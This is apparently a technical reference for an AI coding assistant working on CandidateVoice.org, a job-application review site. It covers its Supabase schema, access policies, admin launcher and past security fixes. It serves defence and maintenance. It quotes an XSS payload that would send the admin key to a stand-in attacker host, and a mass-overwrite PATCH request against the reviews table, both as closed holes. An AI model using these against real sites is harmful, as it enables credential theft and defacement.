# CandidateVoice.org — Technical Reference for Claude Sessions

**Purpose:** This document gives Claude full working context before making any changes to CandidateVoice.org. Read this before writing any code, editing any file, or making any Supabase recommendations. Every architectural decision here is intentional.

---

## 1. Project Overview

CandidateVoice.org is an anonymous job application experience review platform. Job seekers submit reviews of hiring processes (not jobs themselves). Reviews are scored, moderated, and displayed publicly. The platform is built and operated by Education to Action LLC (Joe Frazier, Louisville, KY).

**Live URL:** candidatevoice.org
**GitHub Repo:** github.com/jfraz757/Candidate_Voice
**Branch:** main (auto-deploys to GitHub Pages on push)
**DNS/CDN:** Cloudflare (proxied)
**Contact email:** contact@candidatevoice.org — a Google Workspace alias on joe@educationtoaction.net (candidatevoice.org added as a secondary domain, July 2026). MX records on Cloudflare point to Google; Cloudflare Email Routing is disabled and must stay disabled — re-enabling it would break mail delivery by reclaiming the MX records. DKIM (`google._domainkey`) and DMARC (`_dmarc`) TXT records live in Cloudflare DNS. Replies go out as contact@ via Gmail "Send mail as" + "Reply from the same address the message was sent to." Site mailto links pre-fill the subject "Candidate Voice" (`?subject=Candidate%20Voice`).

---

## 2. Tech Stack

- **Frontend:** Vanilla HTML, CSS, JavaScript — no frameworks, no build step
- **Database:** Supabase (PostgreSQL) — accessed via REST API only
- **Hosting:** GitHub Pages
- **Fonts:** Google Fonts (Inter)
- **Favicon lookup:** Google Favicon API (`https://www.google.com/s2/favicons?domain=X&sz=32`)
- **Analytics:** Cloudflare Web Analytics (automatic mode — zone is Cloudflare-proxied, no code required) + Microsoft Clarity (session recordings/heatmaps, project ID `xr6km3ywvh`). Clarity snippet is in every deployed page's `<head>` except `admin.html`. Added July 2026 to diagnose friction on `submit.html`.
- **Ad conversion tracking:** Meta Pixel (ID `1701634191063097`) on every deployed page except `admin.html`, same rollout as Clarity. Fires a standard `Lead` event on successful submission in both `submit.html` and `index.html`'s inline modal, so Facebook ad campaigns can be measured/optimized natively in Ads Manager. Advanced Matching is intentionally off — no PII (email) is sent to Meta, consistent with the site's anonymity model. Added July 2026.

**Supabase credentials (used in every deployed page):**
```
SUPABASE_URL = "https://lawteswyjpkovzagnshn.supabase.co"
SUPABASE_KEY = "sb_publishable_piPBYVy1yGEj_Iv0RCLtnA_PGzdT1bz"
```
The anon key is intentionally public — scoped by RLS policies. It is used in all deployed files (index.html, entry.html, submit.html, etc.) for public reads and the Me Too upvote, which since December 2026 calls the `increment_upvotes` RPC instead of PATCHing `reviews` (Section 5).

**Bot protection (December 2026):** Cloudflare Turnstile (widget "Website forms", Managed mode, site key `0x4AAAAAAGkviwfohdcA5q0w`, shared with thepeoplesledger.net) on every public form: the index.html submit modal (`#turnstile-review`), submit.html (`#turnstile-submit`), and the company.html comment form (`#turnstile-comment`). Those three pages' CSPs add `https://challenges.cloudflare.com` to `script-src` and `frame-src`. **Verified on the server since 2026-12-07:** reviews go through the `submit_review` function and comments through `submit_company_comment` (`turnstile_server_check.sql`). Each confirms the token with Cloudflare's siteverify from inside Postgres (`http` extension; the widget secret is in Supabase Vault as `turnstile_secret_key`), rejects tokens issued for any other site, and inserts only the form's own columns with `status = 'pending'`. anon and authenticated have **no direct INSERT** on `submissions` or `company_comments`, so skipping the page gets a `401 / 42501`. The entry.html edit form also has a widget (`#turnstile-edit`), so all four public forms carry one. Verified end to end with real browser posts (submission #150, comment #3).

**admin.html holds no key (since 2026-12-07; local only, never deployed).** `admin_server.py` serves it at `http://localhost:8766/admin.html`, and a fetch wrapper at the top of the page's script sends every `/rest/v1/` call to the launcher with a per-launch `X-Admin-Token`. The launcher checks the token and the Host header, then forwards the call to Supabase with the service key from **`.env`** (`SUPABASE_URL`, `SUPABASE_SERVICE_ROLE_KEY`; gitignored). It serves only `admin.html`, `admin_sw.js`, `manifest.json` and image files in `assets/`, so `.env`, `backups/` and the scripts can't be fetched. The old launcher served the whole folder, backups included. It runs at login from the Startup shortcut "CandidateVoice Admin Server" (`pythonw admin_server.py`); `python admin_server.py --open` starts it if needed and opens the page. The service key bypasses RLS entirely. Never put it in any deployed file. Supabase refuses new-style `sb_secret_` keys sent from a browser, which is another reason the key stays in the launcher. The pre-change page is saved as `backups/admin.html.before-launcher-2026-12-07`; the keys in it are dead. `.env` holds a new-style `sb_secret_` key, and **this project's legacy JWT keys (anon and service_role) were disabled on 2026-12-07** (verified: they now get "Legacy API keys are disabled"; the site uses the `sb_publishable_` key and is unaffected).

**Gitignoring admin.html is necessary but NOT sufficient.** An earlier version of this document said the service role key was "safe because admin.html is gitignored and runs locally only." That reasoning was wrong and it hid a critical vulnerability until July 2026. Gitignoring stops the key leaking *through the repo*. It does nothing to stop script *executing inside the page*, and "runs locally" is no protection either — the browser rendering admin.html has the key in scope and full network access to Supabase.

The concrete attack: `buildSubmissionCard()` interpolated `employer_name`, `position_applied`, `review_general`, `review_best`, `review_worst`, and `submitter_email` straight into `innerHTML`. Those strings are written by anonymous strangers through submit.html. `login()` → `loadAll()` → `loadSubmissions("pending")` renders every pending row **on dashboard load, before any approve/reject decision**. So a submission containing `<img src=x onerror="fetch('https://evil.tld/?k='+SUPABASE_ADMIN_KEY)">` exfiltrates the service role key the moment the moderation queue paints — and rejecting it afterward is too late, the script already ran.

**Manual moderation does not mitigate this.** The approval gate protects the *public site*; it cannot protect the *admin panel*, because reviewing a submission requires rendering it. Any design where a human reviews attacker-supplied text in a privileged page has this property.

**Fix (July 2026):** `esc()` (defined just above `statusTag()`) HTML-escapes `& < > " '`. Every interpolation of submission-, review-, comment-, or third-party-API-derived data now goes through it — including the Clearbit autocomplete response in `lookupWebsite()`, which is untrusted input landing in the same privileged context. DB-generated integer IDs (`s.id`, `r.id`, `c.id`) are left unescaped; they are not attacker-controllable. **Rule going forward: any new `${...}` inside an `innerHTML` template string in admin.html must be wrapped in `esc()` unless it is a DB-generated integer.** The People's Ledger admin panel had the same defect in `s.business_name` and was fixed in the same pass.

### Public-page XSS (fixed July 2026)

The same unescaped-`innerHTML` pattern ran through all four public pages. Lower severity than the admin panel — no service role key on these pages — but still live XSS against every visitor.

- **Reflected**, company.html: `companyName` is read from the `?name=` query string (`company.html:292`) and was interpolated raw into three `innerHTML` templates. `company.html?name=<img src=x onerror=...>` ran script for anyone who clicked the link — and those links are shareable, so it travelled.
- **Stored**, all pages: `review_general`, `review_best`, `review_worst`, `position_applied`, `employer_name`, `industry` and `employer_website` rendered raw in `buildCard()` (index), `buildRow()` (leaderboard), the review map (company), and the entry template.
- **Attribute-context**, several: `employer_website` sat inside `src="...favicons?domain=${...}"` and `href="${...}"`, where a `"` breaks out of the attribute. `score_band` sat inside `class="score-${band}"`, same problem.
- **Autocomplete**, index.html: both dropdowns built `onclick="selectEmployer('...')"` with JS-string escaping only (`\\` and `'`), no HTML escaping — a `"` in an employer name broke the attribute. `highlightMatch()` sliced the raw name and re-inserted it around a `<strong>`.

Each page now defines the same `esc()` helper. Two extra helpers where escaping alone is insufficient:

- `safeUrl(url)` — link targets are restricted to `http(s)` before escaping, because escaping does **not** neutralize `javascript:` in an `href`. Anything else returns `#`. Used in company.html and entry.html.
- `jsAttr(val)` (index.html) — for values landing in a quoted JS string inside an inline handler. Escapes for the JS string literal **then** for the HTML attribute; either layer alone is bypassable.

Favicon URLs now use `encodeURIComponent()` on the domain rather than `esc()` — it is a URL parameter, so percent-encoding is both the correct handling and strictly safer here. `highlightMatch()` escapes both inputs *before* slicing, so the `<strong>` wrapper is the only markup that survives.

`document.title = \`${companyName} ...\`` and `.textContent =` assignments are left unescaped **on purpose** — those are string properties, not parsed as HTML. Do not "fix" them; wrapping them in `esc()` would make `&amp;` show up literally in the tab title.

**Rule going forward: same as admin.html — any new `${...}` inside an `innerHTML` template on a public page must go through `esc()`, `safeUrl()`, `jsAttr()` or `encodeURIComponent()` depending on context, unless it is a DB-generated integer.**

---

## 3. File Structure

```
Candidate_Voice/
├── index.html          # Main page — review grid, search, filters, inline submit modal
├── entry.html          # Single review detail page (with score tooltip, upvote, edit)
├── company.html        # Company rollup — aggregate stats + all reviews for one employer
├── submit.html         # Standalone submission form page
├── leaderboard.html    # Four-tab leaderboard: Worst Offenders, Most Reviewed, Best, Ghosting Rate
├── about.html          # About page with scoring methodology breakdown
├── terms.html          # Community guidelines
├── tos.html            # Terms of service
├── assets/
│   ├── Logo_w_name.png
│   └── Logo_w_o_Name.png
├── add_referral_column.sql  # One-time migration: had_referral column on submissions + reviews (run July 2026)
├── add_heard_about_column.sql  # One-time migration: heard_about on submissions + submit_review RPC update (December 2026)
├── atomic_upvote_rpc.sql    # increment_upvotes(bigint) RPC for Me Too + REVOKE of anon's upvotes UPDATE (both applied 2026-12-07)
├── restrict_anon_update_reviews.sql  # Column-scoped anon UPDATE grant (applied 2026-11-10; superseded 2026-12-07 by the REVOKE above)
├── turnstile_server_check.sql  # Server-side Turnstile functions + revoked direct inserts (applied 2026-12-07)
├── admin_server.py     # Local launcher: serves admin.html on localhost:8766 and adds the service key
├── backup_supabase.py  # Daily DB dump to backups/ (reads .env)
├── notify_pending.ps1  # Pending-item Windows notifications (reads .env)
├── backup_to_external.py  # Copies both site folders + CandidateVoice_Marketing to D:\Website_Backups
├── CNAME               # candidatevoice.org
└── .gitignore          # Excludes admin.html, .env, backups/, admin_sw.js, manifest.json
```

Social media images and video (post graphics, the Facebook cover, the 89% reel) are **not** in this repo. They live in `C:\Users\jfraz\CandidateVoice_Marketing\social_media\` (moved 2026-12-07), which `backup_to_external.py` also backs up.

**admin.html is NOT in the repo.** It is gitignored, run locally only, never deployed. It lives at `C:\Users\jfraz\Candidate_Voice\admin.html` on Joe's machine.

---

## 4. Supabase Database Schema

### Three tables: `reviews`, `submissions`, and `company_comments`

These are separate tables with different purposes. Do not conflate them. `reviews` and `submissions` are the core review pipeline; `company_comments` is a separate, lighter feature added June 2026 for general company-level commentary (see below).

#### `reviews` — public-facing approved records
This is what the site displays. Only `status = 'approved'` rows are shown publicly.

| Column | Type | Notes |
|---|---|---|
| id | integer | Primary key, auto-increment |
| employer_name | text | |
| employer_website | text | Used for favicon |
| position_applied | text | |
| date_applied | date | Plain date — no timezone |
| date_rejected | date | Plain date — no timezone |
| ghosted_status | text | ghosted / formal_rejection / interviewing / got_the_job |
| when_ghosted | text | after_applying / after_interview_invite / after_interviewing / after_offer |
| interview_invite | text | yes / no |
| interview_rounds | integer | |
| salary_disclosed | text | yes / no / dont_remember |
| cover_letter_required | text | yes / no / optional / dont_remember |
| take_home_assignment | text | yes / no / dont_remember |
| essay_responses | text | yes / no / dont_remember |
| resume_reentry | text | yes / no / dont_remember |
| had_referral | text | yes / no — "Did you have a referral or reference when applying?" (added July 2026) |
| review_general | text | Free text |
| review_best | text | Free text |
| review_worst | text | Free text |
| upvotes | integer | "Me Too" count |
| experience_score | numeric | 0–100, auto-calculated by DB trigger |
| score_band | text | poor / fair / good / excellent — set by trigger |
| industry | text | One of 17 defined categories |
| verified | boolean | Manually set via admin panel |
| status | text | approved / pending / rejected |
| created_at | timestamp with time zone | |
| updated_at | timestamp with time zone | |
| date_submitted | date | |

**Scoring is handled by a PostgreSQL trigger**, not JavaScript. The trigger function `calculate_experience_score` fires on INSERT and UPDATE via `set_experience_score`. Touching `updated_at` in a PATCH forces the trigger to recalculate the score.

#### `submissions` — moderation holding queue (never public)

| Column | Type | Notes |
|---|---|---|
| id | integer | Primary key |
| employer_name | text | |
| employer_website | text | |
| position_applied | text | |
| date_applied | date | |
| date_rejected | date | |
| ghosted_status | text | |
| when_ghosted | text | |
| interview_invite | text | |
| interview_rounds | integer | |
| salary_disclosed | text | |
| cover_letter_required | text | |
| take_home_assignment | text | |
| essay_responses | text | |
| resume_reentry | text | |
| had_referral | text | yes / no (added July 2026) |
| heard_about | text | How the submitter found the site, free text, max 100 chars (added December 2026). Submissions only, never copied to reviews. See Section 10, note 26 |
| review_general | text | |
| review_best | text | |
| review_worst | text | |
| submitter_email | text | Never displayed publicly |
| status | text | pending / approved / rejected — column default is `'pending'` (fixed June 2026 via SQL: `ALTER TABLE submissions ALTER COLUMN status SET DEFAULT 'pending'`) |
| created_at | timestamp with time zone | |
| industry | text | |
| update_notes | text | Used to flag edits — format: "Update to review ID {id}" |
| review_id | integer | Set by admin.html when a new submission is approved: the id of the `reviews` row it created. When an edit request arrives, admin.html looks up the approved submission with that `review_id` to compare the original submitter email against the editor's |

#### `company_comments` — general company-level commentary (added June 2026)

Separate, deliberately lightweight table for general remarks about an employer that are **not tied to one specific application**. This exists because reviews are strictly per-application (one person, one application, one scored experience), and general company commentary kept arriving mis-filed as edits to unrelated specific reviews (the "Sony ghost jobs" submission was the trigger — someone used the entry.html edit flow to overwrite an unrelated Director, D&I review with general commentary about Sony's hiring culture). Company comments give that impulse a correct home without corrupting individual reviews or the scoring model.

| Column | Type | Notes |
|---|---|---|
| id | bigint | Primary key, `generated always as identity` |
| employer_name | text | NOT NULL. Must match `reviews.employer_name` exactly (case + spacing) or the comment won't surface on that company's page — the company.html query filters on exact match |
| comment_text | text | NOT NULL, CHECK length between 10 and 1000 chars |
| status | text | pending / approved / rejected — column default `'pending'`, CHECK constraint enforces the three values. Frontend also sends `status: "pending"` explicitly in the insert payload, so display never depends on the column default alone (same lesson as `submissions.status`, Section 10 note 11) |
| created_at | timestamptz | default `now()` |

No scoring, no trigger, no edit/update branching — comments are simpler than reviews. There is no `submissions`-style holding queue for comments: a single table holds all three statuses, and the moderation split is done purely by `status` + RLS (public reads only `status = 'approved'`; admin reads pending via the service role key). Index: `company_comments_employer_status_idx` on `(employer_name, status)` to keep the company.html lookup fast.

Schema/migration SQL lives in `company_comments_schema.sql` (run once in the Supabase SQL editor for this project; safe to run as one script — all statements are additive).

---

## 5. RLS Policies (Row Level Security)

RLS is enabled on both tables. Current policies (as of June 2026):

### `reviews`
- **"Public read approved reviews"** — SELECT allowed for public where `status = 'approved'` — all public pages read through this
- **"Public patch upvotes"** — UPDATE allowed for anon + authenticated, scoped to `status = 'approved'` rows only. Until December 2026 this was how the Me Too button worked. ⚠️ **See "Column-scope gap" and "Me Too via RPC" below.**
- **"Allow admin insert reviews"** — INSERT restricted to `authenticated` role only — the service role key in admin.html bypasses this entirely for the approve workflow, so this policy is effectively a safety net against direct anon inserts
- No separate admin UPDATE policy on `reviews` — admin.html uses the service role key which bypasses RLS entirely, so all admin PATCHes (edit approvals, verified toggles) go through without a policy

### Column-scope gap on `reviews` — RLS policies do not restrict columns

**Identified July 2026. Fix APPLIED (`restrict_anon_update_reviews.sql`) — confirmed 2026-11-10:** an anon PATCH of `review_general` returns `401 / 42501 permission denied for table reviews`, while an anon PATCH of `upvotes` returns 204. Both were tested against `id=eq.-1` (matches no rows), which is the safe way to re-check this without touching data. The description below is kept as the record of why the grant matters.

"Public patch upvotes" correctly limits anon to `status = 'approved'` **rows**. It cannot limit **columns** — no RLS policy can. Column scope is controlled by `GRANT`, and the grant on `reviews` is table-wide, so the anon role can write *any* column of any approved row:

```
PATCH /rest/v1/reviews?status=eq.approved
{"review_general":"arbitrary text","experience_score":100,"verified":true}
```

The filter is `status=eq.approved`, not `id=eq.N` — PostgREST applies that to **every approved row in one request** (565 rows as of July 2026). The publishable key is in the page source of every deployed page, so this needs no authentication and no special skill.

**Manual moderation does not mitigate this**, and this is the second time that assumption has hidden a real hole (the first was admin.html XSS, Section 4). This is not a submission — it never enters the `submissions` queue, never appears in the pending tab, and produces no log you would routinely check. It is a direct write to already-published rows. You would find out by noticing your own site looks wrong.

Blast radius is content integrity, not disclosure: anon still cannot `INSERT` (restricted to `authenticated`), cannot `DELETE` (no policy), and cannot read the pending queue. The realistic harm is defamatory text appearing under a named real company on candidatevoice.org.

**The rule to carry forward: an RLS policy answers "which rows?" A `GRANT` answers "which columns?" Any time you give anon write access, you must set both.** Checking only the policy is what made this look safe.

Verify current state with `has_column_privilege` — **not** `has_table_privilege`, which returns true when the role has UPDATE on any column and so reads as unchanged after the fix:

```sql
select has_column_privilege('anon','public.reviews','upvotes','UPDATE')        as can_update_upvotes,
       has_column_privilege('anon','public.reviews','review_general','UPDATE') as can_update_review_text;
```

### Me Too via RPC (December 2026)

Even after the column-scope fix, anon could still PATCH `upvotes` to **any** number (`{"upvotes": 999999}`), and the old button sent the client's own `current + 1`, so concurrent clicks lost votes. entry.html's `upvote()` now POSTs to `/rest/v1/rpc/increment_upvotes` with `{"review_id": id}`. The function (`atomic_upvote_rpc.sql`) is `SECURITY DEFINER` with `search_path` pinned to `public`, adds exactly 1 in one UPDATE, and only touches approved rows. **`review_id` is `bigint` because `reviews.id` is an integer**; the first draft took a `uuid` and would have failed every call. Verified 2026-12-07: an id of 0 returns 204 and changes nothing; a text id returns 400 "invalid input syntax for type bigint".

**Step 2 applied 2026-12-07:** `REVOKE UPDATE (upvotes) ON public.reviews FROM anon;`. Verified against `id=eq.-1` (matches no rows): an anon PATCH of `upvotes` now returns `401 / 42501`, the same as `review_general`, while the RPC still returns 204. **anon has no UPDATE on `reviews` at all**; the "Public patch upvotes" policy no longer grants anything and can be dropped at leisure. `authenticated` still holds a table-wide UPDATE grant; that is not exploitable while there are no user logins, but revoke it before adding any. The browser-side `localStorage` guard (Section 10, note 8) still only stops casual double-clicks; one-vote-per-person would need a votes table keyed on something server-side.

### Backups

`backup_supabase.py` dumps all three tables to `backups/<timestamp>/` as JSON. It reads `SUPABASE_URL` and `SUPABASE_SERVICE_ROLE_KEY` from `.env` (shared with admin_server.py and notify_pending.ps1); it paginates at 1000 rows because PostgREST truncates silently, and it exits non-zero on a zero-row dump so a scheduled run cannot fail quietly.

Supabase's free tier has **no automatic backups**. Before July 2026 there were none at all — a single bad PATCH (above) would have permanently destroyed the whole moderated corpus. Run it before any schema or RLS change.

The "CandidateVoice DB Backup" scheduled task runs it daily at 08:00 UTC-5, a fixed offset, so it runs at 9:00 AM during daylight time and 8:00 AM during standard time (Louisville). Since 2026-10-28 each successful run deletes backups older than 14 days, keeping the earliest backup of each month (a failed or zero-row run deletes nothing). `python backup_supabase.py --prune` shows what would be removed without deleting; add `--yes` to remove. The external-drive copy in `D:\Website_Backups` (the "Website Repos - External Drive Backup" task, 30 minutes after the DB backup: 9:30 AM daylight / 8:30 AM standard) never deletes old backups.

`backups/` is gitignored and must stay that way: the dump includes the full pending queue and submitter email addresses.

### Windows notification on new pending items (Sept 2026)

The "CandidateVoice Pending Alert" scheduled task runs `notify_pending.ps1` every 10 minutes. It asks Supabase for pending `submissions` (reviews and review edits) and pending `company_comments`, and shows one Windows notification per newly seen item; clicking it opens `http://localhost:8766/admin.html` (the script starts admin_server.py first if it isn't running). Already-announced IDs are kept in `backups/.notify_pending_state.json`, and errors go to `backups/notify_pending.log`. It reads the service key from `.env`, like `backup_supabase.py`, and sends a non-browser User-Agent, because PowerShell's default "Mozilla/5.0" makes Supabase refuse an `sb_secret_` key. It only runs while you're logged in and doesn't wake the PC. `install_pending_alert.ps1` creates both tasks (`-Minutes N` changes the interval, `-Uninstall` removes both), and `notify_pending.ps1 -Test` shows a sample notification.

**Logon/unlock reminder (added 2026-12-15).** A second task, "CandidateVoice Pending Reminder", runs `notify_pending.ps1 -Remind` 30 s after logon and 20 s after every unlock. It shows one summary of *everything* still pending, including items already announced, and stays silent when the queue is empty. It also marks everything as announced, so the next 10-minute run doesn't repeat it. Why it exists: the PC spends idle time in Modern Standby (Kernel-Power events 506/507) and wakes for about 25 s every 10 minutes to run the check. A one-time alert raised then lands on a dark screen, goes silently to the notification center, and expires there. That is how reviews 151–155 (submitted 2026-12-10, 8–9 AM ET) were announced but never seen. The unlock trigger is a `MSFT_TaskSessionStateChangeTrigger` (StateChange 8) built through CIM, because `New-ScheduledTaskTrigger` has no unlock option.

It replaced `check_pending_submissions.ps1` (deleted 2026-11-10), which used the anon key. Anon has no SELECT on `submissions`, so that script always counted zero and never fired.

The task launches through `pythonw.exe run_hidden.pyw notify_pending.ps1`, which starts PowerShell with no window. The earlier `conhost.exe --headless` launch still flashed a window on Windows 11. `run_hidden.pyw` must stay in the repo, because `install_pending_alert.ps1` needs it.

### `submissions`
- **"Public insert submissions"** — INSERT allowed for anon + authenticated, `with_check = true`. **Inert since 2026-12-07:** the INSERT grant was revoked from both roles, and all three review forms (submit.html, the index.html modal, the entry.html edit form) go through `submit_review` instead (Section 2).
- **"Allow select submissions"** — SELECT restricted to `authenticated` role only — admin.html reads the pending queue via service role key
- **"Allow update submissions"** — UPDATE restricted to `authenticated` role only — admin.html approve/reject workflow writes via service role key

### `company_comments`
- **"Public read approved comments"** — SELECT allowed for anon + authenticated where `status = 'approved'` — company.html reads approved comments through this
- **"Public insert comments"** — INSERT allowed for anon + authenticated, `with_check = true`. Because the `status` check allows `'approved'`, this let anyone POST an already-approved comment straight onto the live site. **Closed 2026-12-07:** the INSERT grant was revoked from both roles, and company.html goes through `submit_company_comment`, which forces `status = 'pending'`.
- No anon SELECT on pending/rejected rows, and no anon UPDATE/DELETE policy at all — admin.html approve/reject uses the service role key, which bypasses RLS. Same pattern as `submissions`: **anon could INSERT but not read back** (until December 2026, when inserts moved behind `submit_company_comment` and the INSERT grant was revoked), so the anon insert in company.html uses `Prefer: return=minimal` (do not switch it to `return=representation`, that reintroduces the Section 10 note 16 42501 failure). Do NOT add an anon SELECT policy to expose pending comments — the pending queue is meant to stay admin-only.

**Critical:** admin.html's calls go through admin_server.py, which uses the service key, and that bypasses RLS entirely. The RLS policies above govern only what the public anon key can do. If you tighten or change any policy, test the public submission form (anon key path) AND the admin workflow (service role path) separately. A 401 on admin reads almost always means the service key in `.env` is wrong or missing, not an RLS issue. A 403 means the page's launcher token is stale: reload the page.

### Verified policy snapshot — `submissions` (captured June 2026)

This is the authoritative dump of the `submissions` RLS policies, pulled directly from `pg_policy`. RLS on this table has caused repeated site issues, so when any submission write path breaks, re-run the query below and compare against this table FIRST before theorizing. `polcmd` values: `a` = INSERT, `r` = SELECT, `w` = UPDATE.

| polname | polcmd | permissive | with_check | roles |
|---|---|---|---|---|
| Public insert submissions | a (INSERT) | true | `true` | anon, authenticated |
| Allow select submissions | r (SELECT) | true | (none) | authenticated |
| Allow update submissions | w (UPDATE) | true | `status = ANY (ARRAY['pending', 'approved', 'rejected'])` | authenticated |

The single most important fact in this snapshot: **anon can INSERT into `submissions` but cannot SELECT from it.** That asymmetry is intentional. It keeps the moderation queue private. It is also the exact root cause of the `return=representation` failure in Section 10, note 16. Because anon cannot read this table, any anon write to it must use `Prefer: return=minimal`, never `Prefer: return=representation`, or PostgREST will try to read the row back, hit the missing SELECT policy, and fail with a misleading 401 / error 42501.

Query to regenerate this snapshot. Swap the table name to capture the equivalent dump for `reviews`, which has not yet been recorded verbatim. Do that the next time you are in the SQL editor and paste the result here.

```sql
select polname,
       polcmd,
       polpermissive,
       pg_get_expr(polwithcheck, polrelid) as with_check,
       polroles::regrole[] as roles
from pg_policy
where polrelid = 'public.submissions'::regclass;   -- swap to 'public.reviews' for the reviews dump
```

---

## 6. Data Flow — Submission to Publication

```
User fills form (index.html modal OR submit.html)
        ↓
POST to /rest/v1/rpc/submit_review  (Turnstile verified with Cloudflare, then inserted as pending)
        ↓
Joe logs into admin.html locally
        ↓
Admin reads /rest/v1/submissions?status=eq.pending
        ↓
    [APPROVE]                        [REJECT]
        ↓                                ↓
Check update_notes field         PATCH submissions
        ↓                        set status = "rejected"
  Is it an edit?
  (update_notes starts with
  "Update to review ID {id}")
        ↓
   YES: PATCH /rest/v1/reviews?id=eq.{reviewId}
        with only the changed fields
        touch updated_at to trigger score recalc
        ↓
   NO:  POST /rest/v1/reviews
        with all fields, status: "approved"
        ↓
   PATCH submissions set status = "approved"
        ↓
Review appears on live site
```

**Comments flow (`company_comments`) — separate and simpler:**
```
Visitor fills "Add a comment" form on company.html
        ↓
POST to /rest/v1/rpc/submit_company_comment  (Turnstile verified, status forced to pending)
        ↓
Joe logs into admin.html locally → Comments tab
        ↓
Admin reads /rest/v1/company_comments?status=eq.pending  (service role key)
        ↓
   [APPROVE]                          [REJECT]
        ↓                                 ↓
PATCH company_comments             PATCH company_comments
set status = "approved"            set status = "rejected"
        ↓
Comment appears on that employer's company.html Discussion section
(only if employer_name matches an existing employer's name exactly)
```
No edit/update branching, no second table, no score recalc — comments are one table, moderated purely by status.

---

## 7. Page-by-Page Reference

### index.html
- Fetches `reviews` where `status = 'approved'`
- Supports search, pagination, status filter (ghosted/formal_rejection/interviewing/got_the_job), score band filter, industry filter
- Industry pills are dynamically built from live DB values (not hardcoded)
- Has an employer autocomplete (fetches approved `employer_name` + `employer_website` from `reviews`)
- Contains an inline "Share Your Experience" modal that submits to `submissions` (same logic as submit.html)
- Stats bar: total reviews, ghosted count, employer count — fetched from `reviews`
- Cards are rendered by `buildCard(r)`; the whole card is an anchor to `entry.html?id=`. The employer name inside the card is a clickable `<span>` (not a nested anchor) that links to the **live company page (`company.html?name=`)** via the `goToEmployer` helper. **Changed June 2026:** this used to point at the static `employers/{slug}.html` SEO snapshot; it now goes to `company.html?name=` so visitors land one hop from a card on the interactive page where they can read all reviews AND leave a comment. The handler now takes the raw employer name (passed via a `data-employer` attribute, apostrophe/quote-safe) rather than the slug. `slugify()` is no longer called inside `buildCard` but is still defined in the file for `generate-employer-pages.js` parity. See Section 10, note 15.
- Honeypot field: `sub_company_confirm` (hidden, bots fill it, humans don't)
- **Turnstile on the submit modal (December 2026):** `#turnstile-review`, placed just above SUBMIT REVIEW. `submitReview()` refuses to post without a token and resets the widget after success or failure.
- **Load-contention fix (July 2026):** page used to fire six Supabase requests simultaneously, each paying a cold-connection cost (~530-615ms measured). `loadStats()` no longer downloads the full `employer_name` column (it derived a redundant unique-companies count that duplicated what `loadEmployers()` already fetches for autocomplete — now shares that data, deduped case-insensitively). Count-probe queries select `id` instead of `*`. Startup is now two-phase: grid + stat counts load first, then autocomplete and industry pills load after, on the now-warm connection (~150ms vs ~600ms cold). Grid data now arrives ~445ms vs ~707ms before.
- **Mobile filter UI reworked (July 2026):** filters used to push review cards below the fold on mobile. Outcome and Score filter rows got a `.scroll-row` class — mobile-only horizontal scroll (`overflow-x: auto`, hidden scrollbar) instead of wrapping to multiple lines. The Industry filter (the tallest one, since pills are dynamic/unbounded) became a collapsible toggle button + panel on mobile only (`toggleIndustry()` / `syncIndustryToggle()`, `.industry-open` class), collapsed by default so cards are visible immediately; desktop is unaffected (`.industry-pills-panel` uses `display: contents` there so pills still flow inline like Outcome/Score). **Important:** a previous attempt at this collapsible pattern kept breaking — root cause was `loadIndustryPills()`'s error/empty-state handlers setting inline `style.display = "none"` on `#industry-filter-row`, which collides with any collapse logic that also drives display via inline styles. The fix here uses CSS class toggling exclusively and never touches `style.display` — any future change to this row must keep doing the same or the bug will resurface. Hero/search-section padding and font sizes were also trimmed on mobile as part of this pass.
- **Charset fix (July 2026):** `<meta charset="UTF-8">` must be the very first line in `<head>`, before any `<script>` tags. It was previously placed after the Clarity/Meta Pixel script blocks, past the browser's 1024-byte encoding-detection window, which garbled emoji when loaded locally (masked in production by GitHub Pages' charset HTTP header). Fixed on index.html; other pages with large head scripts should be checked if this recurs.
- **Mobile CTA visibility fix (July 2026):** Clarity showed traffic is ~89% Facebook/Instagram in-app mobile browsers, but the only "Share Your Experience" link lived in `.header-nav`, which is `display: none` at the ≤640px breakpoint and replaced by a hamburger-triggered `.mobile-menu`. Result: 71 of 73 sessions in a 3-day sample landed on the homepage, but only 1 ever reached `submit.html` — the CTA wasn't being found, not being rejected. Fixed by adding two always-visible paths that don't depend on the hamburger: (1) `.btn-hero-cta`, a real button in the hero itself, right after the tagline `<p>` and before `.hero-stats`; (2) `.sticky-cta-bar`, a `position: fixed` bar pinned to the bottom of the viewport, mobile-only (≤640px, same breakpoint as the hamburger), with `env(safe-area-inset-bottom)` padding for iOS home-indicator clearance and a matching `body { padding-bottom: 64px }` so it never covers page content. Both link straight to `submit.html`. Desktop is untouched — the existing `.header-nav` CTA still works there and neither new element is a desktop concern. See Section 12 for the CSS classes. **The hero button was later repurposed — see the next note.**
- **Hero CTA changed from "Share your experience" to "Look up a company" (July 2026, shortly after the above).** `.btn-hero-cta` is now a `<button>` calling `focusSearch()`, which scrolls the employer search into view and focuses it after a 400ms delay (focusing immediately makes mobile browsers open the keyboard and fight the smooth scroll). **Why:** a 62-session Clarity review found every positive engagement signal was someone *reading* — About page, leaderboard, a specific company's reviews — while the homepage asked four separate times for a contribution (sticky bar, header nav, mobile menu, hero) before offering the lookup visitors actually arrive wanting. Median session was **12 seconds with 94% of sessions recording zero clicks**. The contribute ask still exists in three places, and the sticky bottom bar is the better host for it since it catches people *after* they have read a review and recognised their own experience. Being a `<button>` rather than an `<a>` it needs `font-family: inherit` and `cursor: pointer` explicitly, both added.
- **"Be the first" empty state (Oct 2026):** a company search that returns zero reviews, with no outcome, score, or industry filter active, now shows "No reviews for {X} yet" with an orange `.btn-hero-cta` button that calls the existing `addNewCompany()`, which opens the submit modal with the employer pre-filled. With any filter active, the generic "No reviews match your search" stays, because the company may have reviews that the filter is hiding. **Why:** someone who searches an unreviewed employer cares about that exact company and is the most likely person to have applied there. The old message was a dead end. Styles: `.state-msg.empty-cta`.
- **Do not diagnose this funnel from `submit.html` pageviews alone.** `index.html` has an inline submit modal, so a visitor can open the form and abandon it without ever generating a `submit.html` pageview. An earlier analysis concluded "only 1 person ever reached the form" from top-pages data and was wrong for exactly this reason. Use the Clarity "Submit form" smart event or session recordings instead.

### submit.html
- Standalone submission form — same fields as the index.html modal
- Has its own employer autocomplete (fetches from `reviews` where `status = 'approved'`)
- Posts to `/rest/v1/rpc/submit_review` (since December 2026; it used to insert into `submissions` directly)
